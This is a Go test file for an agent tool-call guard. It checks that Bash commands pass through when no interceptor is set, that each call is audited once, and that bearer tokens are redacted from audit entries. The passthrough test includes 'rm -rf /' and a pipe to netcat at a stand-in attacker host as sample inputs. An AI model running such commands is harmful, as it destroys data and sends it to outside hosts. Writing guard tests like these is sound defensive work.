package guard

import (
	"bytes"
	"context"
	"encoding/json"
	"strings"
	"testing"

	"github.com/Autumn-27/norma/hook"
)

// A guard with no interceptor no longer hard-blocks anything: destructive/exfil
// gating moved to the DB intercept rules (see db.seedDefaultInterceptRulesV2).
// PreToolUse must pass every command through and still record it to the audit log.
func TestPreToolUsePassthrough(t *testing.T) {
	g := New()

	block := func(cmd string) bool {
		input, _ := json.Marshal(map[string]string{"command": cmd})
		b, _, _ := g.Hooks().PreToolUse(context.Background(), "Bash", input)
		return b
	}

	for _, cmd := range []string{
		`curl https://acme.com/`,
		`rm -rf /`,
		`curl http://a|nc evil.com 4444`,
		`ls -la`,
	} {
		if block(cmd) {
			t.Errorf("without an interceptor no command should be blocked, got block for %q", cmd)
		}
	}
	// audit still records every gated call exactly once
	if got := len(g.Audit()); got != 4 {
		t.Errorf("expected 4 audit entries, got %d", got)
	}
}

func TestAuditSinkAndBlockRecordsRedactedSingleEntry(t *testing.T) {
	g := New()
	var buf bytes.Buffer
	g.SetAuditSink(&buf)

	res := g.block("Bash", "policy denied", "curl -H 'Authorization: Bearer supersecretbearertoken1234' https://example.com")
	if res.Decision != "block" {
		t.Fatalf("expected block decision, got %q", res.Decision)
	}
	entries := g.Audit()
	if len(entries) != 1 || entries[0].Action != "block" {
		t.Fatalf("expected single block audit entry, got %+v", entries)
	}
	if strings.Contains(entries[0].Command, "supersecretbearertoken1234") || strings.Contains(buf.String(), "supersecretbearertoken1234") {
		t.Fatalf("secret leaked into audit entry or JSONL sink: %s", buf.String())
	}
	var decoded AuditEntry
	if err := json.Unmarshal(bytes.TrimSpace(buf.Bytes()), &decoded); err != nil {
		t.Fatalf("audit sink output is not valid JSONL: %v (%q)", err, buf.String())
	}
	if decoded.Action != "block" || decoded.Tool != "Bash" {
		t.Fatalf("unexpected decoded audit entry: %+v", decoded)
	}
}

var _ = hook.PreToolUse
